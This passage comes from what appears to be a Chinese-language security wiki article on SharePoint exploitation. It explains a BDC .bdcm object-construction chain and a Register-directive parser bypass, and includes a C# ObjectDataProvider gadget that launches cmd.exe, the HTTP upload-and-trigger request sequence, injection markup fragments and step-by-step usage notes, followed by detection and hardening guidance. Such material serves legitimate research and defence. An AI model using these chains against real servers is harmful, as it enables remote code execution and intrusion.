- 规则在本地创建、不经 GPO，容易绕过基于域策略的基线；检测应比对规则来源与 `program`/发布者。
- 网络边界另有出站过滤时，单靠主机规则不能保证 C2 可达。
- 规则名与 Defender 真实维护规则重名会造成排查干扰，清理时需核对完整规则属性。

## 4.8 无 webroot shell 的页面提供与 IIS 侧后利用

* post-RCE 的 ASP.NET virtual-path provider 可以在没有 webroot shell 的情况下提供页面，或拦截虚拟路径缓存处理；该技巧的站内独立小节待建。
* IIS 后利用与 web.config 滥用的通用面见 [IIS](../../Web%20Servers%20&%20Middleware/IIS/README.md)。

---

# 0x05 BDC 模型元数据作为 .NET 对象构造 sink

## 5.1 BDC 模型与对象构造原语

SharePoint Business Data Connectivity（BDC）模型可以作为 XML 对象图描述使用，而不只是被动的数据库 schema。`TypeDescriptor` 可以命名一个 .NET 类型，并为其字段或属性包含嵌套 descriptor<sup>[11]</sup>。早期的 BDC 研究（CVE-2019-1257）已经表明：信任模型定义的方法参数类型会暴露攻击者可控的 `XmlSerializer` 流，因此 `.bdcm` 的上传与执行权限构成一条安全边界<sup>[9]</sup>。现代版本上的同类对象构造链是 CVE-2026-63520（Rapid7 分析基于 SharePoint Server Subscription Edition 16.0.19725.20210），见 [11]、[12]<sup>[11][12]</sup>。

## 5.2 无限制类型解析与反射属性赋值

### 5.2.1 机制

对 `Database` LOB 系统，`DbTypeReflector.ResolveDotNetType()` 会把短于 15 个字符的类型名交给受限的基础解析器，而把 15 个字符及以上的名字直接传给 `Type.GetType(name, throwOnError: true)`。没有程序集/类型 allowlist 时，一个程序集限定 `TypeName` 因此可以选择 Global Assembly Cache 中可用的类。随后 `DotNetTypeReflector.Instantiate()` 递归构造嵌套 descriptor、转换默认值，并通过反射赋值。关键审计原语是**攻击者选择的类型 + 递归构造 + 反射属性 setter**，即使不存在传统 formatter 也成立<sup>[11]</sup>。

属性赋值可能执行代码而不只是存数据。`ObjectDataProvider` 链使用嵌套的 `ProcessStartInfo` 与 `Process`；设置 `ObjectInstance` 会刷新 provider，并在该对象上调用 `MethodName` 选中的方法。通用 gadget 的内部机制见 [.NET deserialization · §6.1 ObjectDataProvider + ExpandedWrapper Gadget](../../User%20input/Structured%20objects/Deserialization/README.md#61-objectdataprovider--expandedwrapper-gadget)<sup>[10][11]</sup>。

### 5.2.2 怎么用

```csharp
var odp = new ObjectDataProvider { MethodName = "Start" };
var psi = new ProcessStartInfo {
    UseShellExecute = false,
    CreateNoWindow = true,
    FileName = "cmd.exe",
    Arguments = "/c whoami > C:\\Windows\\Temp\\bdc.txt"
};
var process = new Process { StartInfo = psi };
odp.ObjectInstance = process; // Refresh -> reflective Process.Start()
```

这段 C# 演示的是 gadget 的赋值触发方式；完整的恶意 `.bdcm` 模型 XML（`Database` LOB、`TypeDescriptor` 嵌套与 `DefaultValue`）见 [11]<sup>[11]</sup>。

### 5.2.3 条件与失败场景

- 必须先具备 `.bdcm` 上传与执行权限；这是该链的核心安全边界。
- 类型名需达到 15 个字符才会走 `Type.GetType` 直通路径，短名受基础解析器限制。
- 目标类型必须在 GAC 或可加载程序集中存在，并且能在当前进程上下文构造。
- 完整 `.bdcm` 模型 XML 与 15 字符阈值的代码路径见 [11]；本文不重复展开<sup>[11]</sup>。
- `ObjectDataProvider`/`ProcessStartInfo` 是否可用取决于 LOB 类型与 .NET 上下文。

## 5.3 先存储、后物化

### 5.3.1 机制

上传模型只是把对象图存起来。要触发危险行为，必须到达默认值构造：一个包含 `FindSpecificDefault` 的 Client Object Model 请求会调用 `CreateDefaultParameterInstancesInternal`，最终进入 `DotNetTypeReflector.Instantiate()`，因此危险 setter 在需要任何数据库结果之前就会执行。精简的请求序列如下<sup>[11]</sup>：

```http
POST /_api/web/folders
{"__metadata":{"type":"SP.Folder"},"ServerRelativeUrl":"BusinessDataMetadataCatalog"}

POST /_api/web/GetFolderByServerRelativeUrl('BusinessDataMetadataCatalog')/Files/add(url='model.bdcm',overwrite=true)

POST /_vti_bin/client.svc/ProcessQuery
...
<Method Name="FindSpecificDefault" ... />
```

这些请求正常需要已授权身份与有效的 `X-RequestDigest`；一个独立的认证绕过 CVE-2026-55040（JWT token 认证绕过）如果同时提供 Bearer token 与 digest，就能把后认证原语变成未认证链<sup>[11][12]</sup>。

不要假定只有一种 LOB 类型或 gadget。另一条独立链使用 `DotNetAssembly` LOB 解析并实例化 `System.Web.UI.LosFormatter`，再用模型提供的默认值调用其 `Deserialize` 实例方法。这说明持久的问题是**不安全的类型选择与物化**，而不是某个 `ObjectDataProvider` 签名<sup>[12]</sup>。

### 5.3.2 怎么用

三步请求依次为：创建 `BusinessDataMetadataCatalog` 文件夹、上传 `model.bdcm`、通过 `ProcessQuery` 触发 `FindSpecificDefault`。本文的 `ProcessQuery` 块以 `...` 节略；Rapid7 文中给出了完整的 `<Request>`（含 `FindSpecificDefault`、`ObjectPathId` 与 entity/lobSystemInstance 标识），可按目标 entity 名替换后重放<sup>[11]</sup>。

### 5.3.3 条件与失败场景

- 正常路径需要授权身份与 `X-RequestDigest`；没有独立认证绕过时，未认证请求会被拒绝。
- 本文的 `ProcessQuery` 请求体为节略；完整方法名、参数与 entity 标识见 [11]，不能仅凭本文的 `...` 块重放<sup>[11]</sup>。
- 若上传后没有任何请求触发默认值构造，存储的对象图不会执行。
- 上传大小、格式限制与 `.bdcm` 解析策略未给出，可能在校验阶段失败。

## 5.4 检测线索

应关联服务器、代理与端点信号，而不是只匹配单一 payload 家族<sup>[11][12]</sup>：

- 创建 `BusinessDataMetadataCatalog`，随后通过 `/_api/web/GetFolderByServerRelativeUrl(...)/Files/add` 上传 `.bdcm`。
- `/_vti_bin/client.svc/ProcessQuery` 请求体包含 BDC entity 标识，以及 `FindSpecificDefault` 之类的方法。
- 异常的 assembly-qualified `TypeName` 值，尤其是引用 `ObjectDataProvider`、`System.Diagnostics.Process`、`ProcessStartInfo` 或 `LosFormatter`。
- SharePoint 的 `w3wp.exe` 出现异常子进程；即使模型换了 LOB 或 gadget，也应保留这条进程树信号。

---

# 0x06 Web Part Register-directive 解析器不同步

## 6.1 检查片段与最终解析输入不一致

### 6.1.1 机制

`ToolPane.GetPartPreviewAndPropertiesFromMarkup()` 把提交的 Web Part markup 拆成 Register-directive blob 与服务器控件/tag blob。`EditingPageParser.VerifyControlOnSafeList()` 在 `documentDesigner.CreateNestedElementDesigner()` 解析重组后的 markup 之前检查已注册类型。因此安全问题是：**被检查的片段**是否与**最终解析器输入**完全一致<sup>[13]</sup>。

`Microsoft.Web.Design.RegisterDirective.GetHtml()` 在双引号内写属性值来重建每条指令，却不转义内嵌的双引号。因此一个单引号的 source 属性可以往重组后的 markup 注入另一条 Register 指令。下面这一行只是该边界变化的示意，不是可直接发送的 markup<sup>[13]</sup>：

```xml
<Register TagPrefix='x' TagName='y' Src='z" %><%@ Register TagPrefix="__z" TagName="__c" Src="zz' />
```

仅用这种方式注入一条完整的危险指令仍然会失败：重组后的 Register 文本会再次被 `ValidateTypeNames()` 检查。绕过方法是将第二条指令**拆分**到 Register blob 与 tag blob 两侧：Register 侧留下一个未闭合的 `ignoreParentFrozen='` 属性，tag 侧补上闭合引号以及 `TagPrefix`、`Namespace` 和指令终止符。Designer 模式的 `TemplateParser.ProcessAttributes()` 会忽略 `ignoreParentFrozen`，因此危险类型在单独校验的表示中不存在，却在 designer 解析拼接文本时出现。下面的缩写片段是示意，不是可运行的请求。关键行为是「分别检查过的文本在之后被重新拼接」。这是 SafeControls/类型检查绕过，而不只是引号转义 bug<sup>[13]</sup>。

```text
<%@ Register Tagprefix="asdf" tagname="test" Src='/_controltemplates/15/AclEditor.ascx"  %> <%@ Register ignoreParentFrozen=&apos; ' %>
<Update Tagprefix="" /> asdf &apos; Tagprefix="publishingribbon" Namespace="some dangerous namespace" %>
```

### 6.1.2 怎么用

1. 用单引号属性构造可闭合的 Register 指令，使 `GetHtml()` 重建时产生新的指令边界。
2. 不要提交完整的第二条指令；把 `ignoreParentFrozen='` 留在 Register blob，把闭合引号、`TagPrefix`、`Namespace` 与终止符放到 tag blob。
3. 让 designer 路径解析拼接后的文本，使危险类型进入未单独校验的表示。

两个片段都不可直接执行，且完整 PoC 请求未给出。

### 6.1.3 条件与失败场景

- 单独注入完整危险指令会被 `ValidateTypeNames()` 拦下，必须跨 blob 拆分。
- 片段是 schema 级示意，不是可直接发送的请求；缺少完整 markup 与参数。
- 必须能到达 ToolPane 的 markup 解析器；可达性见 6.3。
- 该 parser 缺陷是 CVE-2026-65660，影响 SharePoint 2013/2016/2019/Subscription Edition，在 2026-08-11 更新中修复；该更新默认禁用 `ToolPane.GetPartPreviewAndPropertiesFromMarkup()`，因此该绕过在补丁后不再可用。但 Viettel 指出 `XamlServices.Parse()` 内存马路径仍可在打补丁的版本上使用，不能把 2026-08-11 更新当作该技巧的终点<sup>[13]</sup>。

## 6.2 不安全类型注册后的执行路径

### 6.2.1 机制

完成不安全类型注册后，已演示的执行路径使用 `System.Data.Services.Internal.ExpandedWrapper` 与 `System.Windows.Data.ObjectDataProvider` 调用 `System.Xaml.XamlServices.Parse()`，由它处理经 `LosFormatter` 编码的 `ActivitySurrogateSelector` 图。`System.Windows.Markup.XamlReader.Parse()` 在受限 IIS 池中读取 Event Tracing 注册表设置时可能失败，`XamlServices.Parse()` 可以避开该失败。`ExpandedWrapper`/`ObjectDataProvider` 的通用机制见 [.NET deserialization · §6.1](../../User%20input/Structured%20objects/Deserialization/README.md#61-objectdataprovider--expandedwrapper-gadget)<sup>[13]</sup>。最终代码在 SharePoint 工作进程上下文中运行，并可仅在内存中布置，不需要 ASPX 文件。

### 6.2.2 怎么用

执行路径是：不安全类型注册 → `ExpandedWrapper` + `ObjectDataProvider` → `XamlServices.Parse()` → 处理 `LosFormatter` 编码的 `ActivitySurrogateSelector` 图 → 在 `w3wp.exe` 内执行。可执行的完整 gadget 载荷未给出。

### 6.2.3 条件与失败场景

- 必须先完成 6.1 的类型检查绕过；没有类型注册，执行路径不会启动。
- `XamlReader.Parse()` 在受限 IIS 池中可能因 Event Tracing 注册表读取失败；应改用 `XamlServices.Parse()`。
- `ActivitySurrogateSelector` 图必须按 `LosFormatter` 编码，编码不符时解析失败。
- 内存中执行仍依赖 `w3wp.exe` 代码执行上下文；不能绕过进程本身的限制。

## 6.3 ToolPane 认证前的可达性

### 6.3.1 机制

直接请求 `ToolPane.aspx` 会走到 `ToolpanePage.OnInit()` 与 `SPUtility.EnsureAuthentication()`。在同时受另一条已单独修复的认证路径影响的构建上，一个可匿名访问、派生自 `WebPartPage` 且含 `WebPartZone` 的页面可以先调用 `ToolPaneCreationAndInitialization()`。研究使用经过 `/_layouts/15/AddGallery.aspx?DisplayMode=Edit&a=/ToolPane.aspx` 的 Web Part POST 到达 parser。**这不是通用的预认证利用**：已演示的链要求匿名可达的 Web Part 页，以及缺少 June 2026 认证修复的构建；否则 Register parser 缺陷需要低权认证的 SharePoint 账号，除非存在另一条独立认证绕过。Register parser 缺陷（CVE-2026-65660，影响 SharePoint 2013/2016/2019/SE）在 2026-08-11 更新中修复；June 2026 的认证修复对应 2026-06-09 的补丁，Viettel 不知道该补丁的 CVE 编号<sup>[13]</sup>。

### 6.3.2 怎么用

通过 `/_layouts/15/AddGallery.aspx?DisplayMode=Edit&a=/ToolPane.aspx` 发送 Web Part POST，让匿名 Web Part 页先执行 `ToolPaneCreationAndInitialization()`，再进入 parser。完整请求体未给出。

### 6.3.3 条件与失败场景

- 缺少 2026-06-09 认证修复是前提；该修复对应的 CVE/KB 编号未给出<sup>[13]</sup>。
- 必须存在匿名可达的 `WebPartPage` + `WebPartZone`；没有这样的页面时链不成立。
- 不满足上述条件时，需要低权认证账号或另一条独立认证绕过。
- 明确不是通用预认证利用，不能把该路径套到任意 SharePoint 站点。

---

# 0x0A 防御与工具

## A.1 检测

以下检测项中，标注具体参考的条目来自前文利用分析；未标注者为基于机制的推导，不对应具体公告或版本。

- **ToolPane 请求**：监控 `/_layouts/15/ToolPane.aspx` 的 POST，关注 `MSOtlPn_Uri`/`MSOtlPn_DWP` 参数、指向 `/_layouts/SignOut.aspx` 的 `Referer`、`ToolPane.aspx` 路径末尾多余的 `/`、异常 Assembly 名（`Microsoft.PerformancePoint.Scorecards`、`ExpandedWrapper`）、以及同一 POST 携带大块 Web Part/XML 数据；这些是 2025 ToolShell 链的强信号（基于机制推导，参见 3.2–3.6）<sup>[7][8]</sup>。
- **BDC 操作**：创建 `BusinessDataMetadataCatalog`、上传 `.bdcm`、`ProcessQuery` 含 `FindSpecificDefault`，以及异常的 assembly-qualified `TypeName`<sup>[11][12]</sup>。
- **机器密钥与 ViewState**：机器密钥在多个站点/农场复用、`__VIEWSTATE` 异常、公开仓库中出现生产 machineKey、`ysoserial.net` 特征流量（基于机制推导，参见 2.2、3.4）。
- **配置文件外带**：`LAYOUTS` 目录新增或修改 `debug_dev.js`、`spinstall0.aspx` 及其他可下载文件；将文件时间与 Web 访问日志关联（基于机制推导，参见 4.1–4.3）。
- **配置解密**：`aspnet_regiis.exe -px` 调用、`web.config`/`ApplicationHost.config` 异常读取（基于机制推导，参见 4.5）。
- **持久化**：`SYSCHECK` 等健康主题的一次性计划任务、`/ru SYSTEM /sc once /st` 参数、`WindowsTempUpdate`/`WaaSMaintainer`/`MicrosoftTelemetryHost` 服务，以及磁盘文件名与 PE `OriginalFileName` 不一致（参见 4.6）。
- **防火墙规则**：名为 `Microsoft MsMpEng` 的本地出站规则，`program` 指向 Defender 但规则来源不是 GPO；核对规则名、程序路径与发布者是否一致（参见 4.7）。
- **勒索与 side-loading**：`dllhijacked.dll`/`My7zdllhijacked.dll`、`7z.exe` 同目录 DLL、`bbb.msi` ➜ `clink_x86.exe` ➜ `clink_dll_x86.dll` ➜ `d3dl1.dll` 链，以及 `.x2anylock` 扩展名（参见 4.4）。

## A.2 加固

- **补丁节奏**：修复 CVE-2025-49704/49706/53770/53771、CVE-2026-63520（2026-08-11）与 CVE-2026-65660（2026-08-11）；确保 2026-06-09 的认证修复与 2026-08-11 的 Register parser 修复已安装。具体 KB/公告编号按厂商公告核对，不要用本文的 CVE 列表代替版本盘点。
- **machineKey 治理**：每个农场使用唯一且随机的 `validationKey`/`decryptionKey`，轮换所有从示例或文档复制来的密钥；把「多个站点共享同一 machineKey」当作高风险配置排查（基于机制推导）。
- **ToolPane 与设计端点**：限制 `ToolPane.aspx`、`AddGallery.aspx` 等设计/编辑端点的访问来源，禁止匿名 Web Part 页；对必须开放的编辑功能使用强认证（基于机制推导）。
- **BDC 权限**：收紧 `.bdcm` 上传与执行权限，只允许可信管理员操作 `BusinessDataMetadataCatalog`；为 BDC 类型解析增加 allowlist，避免任意 assembly-qualified `TypeName` 进入 `Type.GetType`（基于机制推导，参见 0x05）。
- **应用池最小权限**：不要跨农场复用同一个 `IIS APPPOOL\SharePoint` 域账号，也不要让它成为本地管理员；怀疑配置被解密后轮换 SQL/SMTP/服务账号（基于机制推导，参见 4.5）。
- **文件系统**：限制 `w3wp.exe` 对 `LAYOUTS` 的写权限，部署文件完整性监控；禁止 LAYOUTS 下的非预期 ASPX/JS 可下载文件（基于机制推导，参见 4.1–4.3）。
- **出站与主机**：对 Web 层实施出站过滤，阻断硬编码 C2 指标；审计本地防火墙规则与 GPO 的差异，核对 `program` 与发布者（基于机制推导，参见 4.4、4.7）。
- **检测基线**：保留计划任务历史 XML，记录服务创建事件，关联 `w3wp.exe` 进程树与 IIS 访问日志（基于机制推导，参见 4.6、5.4）。

## A.3 工具

- **curl**：枚举与请求复现，见 2.1 的命令。
- **Burp Suite**：拦截、改写与重放 ToolPane 请求，观察 `Referer`（`/_layouts/SignOut.aspx`）、`MSOtlPn_Uri`/`MSOtlPn_DWP` 与 `__VIEWSTATE`。
- **ysoserial.net**：生成 .NET gadget 链；与 `ViewStateGenerator.exe` 配合伪造 ViewState，见 3.4.2。
- **ViewStateGenerator.exe**：按 `--validation-key`/`--decryption-key` 生成 payload；仓库与安装来源未给出。
- **ysodom**：作为 ViewState 伪造工具列出；仓库与用法未给出。
- **SharePointURLBrute.py**：枚举站点与站点集，路径为 `Office365-ADFSBrute/SharePointURLBrute.py`；仓库未给出。
- **aspnet_regiis.exe**：用 `-px` 解密 `connectionStrings`/`appSettings`，见 4.5；`-pri` 参数含义未解释。
- **Potato**：3.6 中提到的本地提权工具；具体工具与参数未给出。

## 参考资料

- [1] [Unit42 – Active Exploitation of Microsoft SharePoint Vulnerabilities](https://unit42.paloaltonetworks.com/microsoft-sharepoint-cve-2025-49704-cve-2025-49706-cve-2025-53770/)
- [2] [Microsoft Security Advisory – CVE-2025-49704](https://msrc.microsoft.com/update-guide/en-US/vulnerability/CVE-2025-49704)
- [3] [Unit42 – Project AK47: Uncovering a Link to the SharePoint Vulnerability Attacks](https://unit42.paloaltonetworks.com/ak47-activity-linked-to-sharepoint-vulnerabilities/)
- [4] [Microsoft Security Advisory – CVE-2025-53770](https://msrc.microsoft.com/update-guide/en-US/vulnerability/CVE-2025-53770)
- [5] [Check Point Research – Ink Dragon's Relay Network and Stealthy Offensive Operation](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [6] [CISA – ToolShell exploitation IOCs and activity（Sigma rule PDF）](https://www.cisa.gov/sites/default/files/2025-08/CMA_SIGMA_251132_1_CVE_2025_53770_ToolShell_TLP_CLEAR.pdf)
- [7] [Securelist – Analysis of the ToolShell vulnerabilities and exploit code](https://securelist.com/toolshell-explained/117045/)
- [8] [Eye Security – SharePoint Under Siege: ToolShell Exploit (CVE-2025-49706 & CVE-2025-49704)](https://labs.eye.security/sharepoint-under-siege/)
- [9] [ZDI – CVE-2019-1257: Code Execution on Microsoft SharePoint Through BDC Deserialization](https://www.zerodayinitiative.com/blog/2019/9/18/cve-2019-1257-code-execution-on-microsoft-sharepoint-through-bdc-deserialization)
- [10] [ysoserial.net – ObjectDataProviderGenerator.cs（源码）](https://github.com/pwntester/ysoserial.net/blob/master/ysoserial/Generators/ObjectDataProviderGenerator.cs)
- [11] [Rapid7 – Technical Analysis of Microsoft SharePoint Remote Code Execution vulnerability CVE-2026-63520](https://www.rapid7.com/blog/post/ra-microsoft-sharepoint-remote-code-execution-cve-2026-63520/)
- [12] [VulnCheck – Exploiting SharePoint: CVE-2026-55040 and CVE-2026-63520 RCE Chain](https://www.vulncheck.com/blog/cve-2026-63520-sharepoint-unsafe-type-rce)
- [13] [Viettel Cyber Security – SharePoint CVE-2026-65660: From Anonymous Access to Pre-Auth RCE via EditingPageParser Type-Check Bypass](https://blog.viettelcybersecurity.com/sharepoint_cve-2026-65660/)
- [14] [Microsoft Security Advisory – CVE-2025-49706](https://msrc.microsoft.com/update-guide/en-US/vulnerability/CVE-2025-49706)
- [15] [Microsoft Security Advisory – CVE-2025-53771](https://msrc.microsoft.com/update-guide/en-US/vulnerability/CVE-2025-53771)